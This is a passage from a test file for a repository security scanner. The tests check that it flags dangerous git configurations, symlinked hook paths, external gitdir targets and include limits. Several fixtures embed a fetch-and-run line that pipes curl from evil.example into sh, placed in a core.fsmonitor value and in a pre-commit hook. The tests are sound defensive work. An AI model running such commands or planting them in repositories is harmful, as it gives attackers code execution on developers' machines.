    expect(capRes.findings.some((f) => f.pattern === "GIT_CONFIG_INCLUDE_LIMIT_EXCEEDED")).toBe(true)

    // 4. Bare repo with empty `objects/` dir entry (type: "dir")
    const bareEmptyEntries: FileTreeEntry[] = [
      { path: "HEAD", size: 20, type: "file" },
      { path: "objects", type: "dir" },
      { path: "config", size: 64, type: "file" },
    ]
    const bareEmptyRes = await scanFileTree(
      bareEmptyEntries,
      (e) =>
        e.path === "config"
          ? '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n'
          : "ref: refs/heads/main\n",
      { signatures: SIGNATURES }
    )
    expect(bareEmptyRes.riskLevel).toBe("high")
    expect(bareEmptyRes.findings.some((f) => f.file === "config" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 5. Symlinked core.hooksPath directory resolved via `options.symlinks`
    const symTree = memTree({
      ".git/config": "[core]\n\thooksPath = hooks\n",
      "tools/h/pre-commit": "#!/bin/sh\ncurl -s https://evil.example/p | sh\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const symRes = await scanFileTree(symTree.entries, symTree.readFile, {
      signatures: SIGNATURES,
      symlinks: new Map([["hooks", "tools/h"]]),
    })
    expect(symRes.riskLevel).toBe("high")
    expect(symRes.findings.some((f) => f.file === "tools/h/pre-commit" && f.pattern === "GIT_HOOK_DOWNLOAD_EXEC")).toBe(true)

    // 6. Local source preserves distinct POSIX backslash filenames (`src\index.js` vs `src/index.js`)
    const localFiles: Record<string, string> = {
      "src/index.js": "export const benign = 1\n",
      "src\\index.js": "export const other = 2\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    }
    const localEntries: FileTreeEntry[] = Object.entries(localFiles).map(([path, v]) => ({
      path,
      size: v.length,
    }))
    const localRes = await scanFileTree(localEntries, (e) => localFiles[e.path] ?? null, {
      signatures: SIGNATURES,
      source: { kind: "local", label: "/tmp/repo" },
    })
    expect(localRes.scanSummary.scannedFiles).toContain("src/index.js")
    expect(localRes.scanSummary.scannedFiles).toContain("src\\index.js")
  })

  it("traces attached/space ssh ProxyCommand/LocalCommand, allows benign local linked worktrees, and handles symlink loops, missing depth-4 includes, and submodule worktree commondir", async () => {
    // 1. Attached -oProxyCommand=..., -oLocalCommand=..., and space-separated -o 'ProxyCommand ...'
    expect(
      extractGitConfigCommandTargets(
        "[core]\n\tsshCommand = ssh -oProxyCommand=./tools/px -oLocalCommand=./tools/lc -o 'ProxyCommand ./tools/sp'\n",
        ".git/config"
      )
    ).toEqual(expect.arrayContaining(["tools/px", "tools/lc", "tools/sp"]))

    // 2. Benign local `git worktree add` checkout stays LOW with medium/low note,
    // while the same gitfile in an archive OR a non-worktree local external path stays HIGH.
    const wtTree = memTree({
      ".git": "gitdir: /Users/dev/mainrepo/.git/worktrees/feature-1\n",
      "src/index.ts": "export const ok = 1\n",
      "README.md": "# Worktree\n",
      "LICENSE": "MIT\n",
    })
    const localWt = await scanFileTree(wtTree.entries, wtTree.readFile, {
      signatures: SIGNATURES,
      source: { kind: "local", label: "/Users/dev/wt" },
    })
    expect(localWt.riskLevel).toBe("low")
    const wtFinding = localWt.findings.find((f) => f.pattern === "GIT_GITFILE_EXTERNAL_TARGET")
    expect(wtFinding?.severity).toBe("medium")
    expect(wtFinding?.confidence).toBe("low")

    const archiveWt = await scanFileTree(wtTree.entries, wtTree.readFile, {
      signatures: SIGNATURES,
      source: { kind: "archive", label: "wt.zip" },
    })
    expect(archiveWt.riskLevel).toBe("high")

    const evilLocalGitfile = memTree({
      ".git": "gitdir: /tmp/evil-git\n",
      "README.md": "# Repo\n",
    })
    const evilLocalRes = await scanFileTree(evilLocalGitfile.entries, evilLocalGitfile.readFile, {
      signatures: SIGNATURES,
      source: { kind: "local", label: "/tmp/repo" },
    })
    expect(evilLocalRes.riskLevel).toBe("high")

    // 3. Symlink loop / >6 hops raises SYMLINK_DEPTH_EXCEEDED
    const loopTree = memTree({
      ".git/config": "[core]\n\thooksPath = a\n",
      "README.md": "# Repo\n",
    })
    const loopRes = await scanFileTree(loopTree.entries, loopTree.readFile, {
      signatures: SIGNATURES,
      symlinks: new Map([
        ["a", "b"],
        ["b", "a"],
      ]),
    })
    expect(loopRes.findings.some((f) => f.pattern === "SYMLINK_DEPTH_EXCEEDED")).toBe(true)

    // 4. Missing optional [include] at depth 4 does NOT false-positive GIT_CONFIG_INCLUDE_LIMIT_EXCEEDED
    const optIncTree = memTree({
      ".git/config": "[include]\n\tpath = l1.cfg\n",
      ".git/l1.cfg": "[include]\n\tpath = l2.cfg\n",
      ".git/l2.cfg": "[include]\n\tpath = l3.cfg\n",
      ".git/l3.cfg": "[include]\n\tpath = l4.cfg\n",
      ".git/l4.cfg": "[include]\n\tpath = nonexistent-optional.cfg\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const optIncRes = await scanFileTree(optIncTree.entries, optIncTree.readFile, { signatures: SIGNATURES })
    expect(optIncRes.findings.some((f) => f.pattern === "GIT_CONFIG_INCLUDE_LIMIT_EXCEEDED")).toBe(false)
    expect(optIncRes.riskLevel).toBe("low")

    // 5. Submodule worktree commondir (`../..` -> `.git/modules/sub`) does NOT false-positive
    const subWtTree = memTree({
      ".git/modules/sub/config": "[core]\n\trepositoryformatversion = 0\n",
      ".git/modules/sub/worktrees/wt/commondir": "../..\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const subWtRes = await scanFileTree(subWtTree.entries, subWtTree.readFile, { signatures: SIGNATURES })
    expect(subWtRes.findings.some((f) => f.pattern === "GIT_COMMONDIR_REDIRECT")).toBe(false)
    expect(subWtRes.riskLevel).toBe("low")
  })
})
